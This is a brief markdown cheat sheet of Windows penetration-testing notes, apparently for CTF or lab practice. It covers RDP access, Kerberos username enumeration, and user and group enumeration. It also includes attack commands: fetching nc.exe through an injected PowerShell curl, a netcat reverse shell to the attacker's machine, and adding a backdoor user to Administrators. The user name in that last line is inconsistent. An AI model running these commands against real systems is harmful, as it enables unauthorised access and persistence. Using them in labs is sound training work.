### Linux equivalents e.g. `dir -force` or `dir /a`
https://www.lemoda.net/windows/windows2unix/windows2unix.html

### Check for system version
`systeminfo` which coincidently with Metasploit `sysinfo`

### RDP
##### xfreerdp
```
xfreerdp /dynamic-resolution +clipboard /cert:ignore /v:IP /u:USER /p:'Password'
```

### File Transfer
https://www.hackingarticles.in/file-transfer-cheatsheet-windows-and-linux/

or 

https://academy.hackthebox.eu/module/24

### Using kerbrute userenum to enumerate valid domain usernames via Kerberos
`kerbrute userenum -d spookysec.local --dc spookysec.local userlist.txt -t 100`

### Listening on the box / Reverse ping listener
`tcpdump -i utun4 icmp` or like `sudo tcpdump -i tun0 icmp`.
when doing this. ping different from linux. `ping -n 5 ip`. `n` is count here not `c`

### Getting reverse shell
##### uploading via powershell & curl
```
# https://github.com/moparisthebest/static-curl
# locate nc.exe on your kali
sqli or other cmd | powershell curl target:ip/nc.exe -o nc.exe
nc.exe kali port -e powershell
```
#### rlwrap is better when doing windows 
```
# https://tanguy.ortolo.eu/blog/article88/rlwrap
rlwrap nc -nvlp 4242
```

### Users
##### list all users
`net users`
##### get details
`net user bob` it gives you more details about the user Bob, including which groups they belong to.

* `net user` then it gives you a list of users.
* `net user Guest` then it gives you more details about the Guest user, including which groups they belong to.
* `net localgroup` then it gives you a list of local groups.
* `net localgroup Users` then it gives you more details about the Users group, including the members.

##### add a user to Administrators group
`net user avlin passw0rd! /add ; net localgroup administrators alvin /add`

### Compile c/c++
`x86_64-w64-mingw32-gcc -o shell.exe ProgramName.c`

### Check files/folder permissions
`icacls`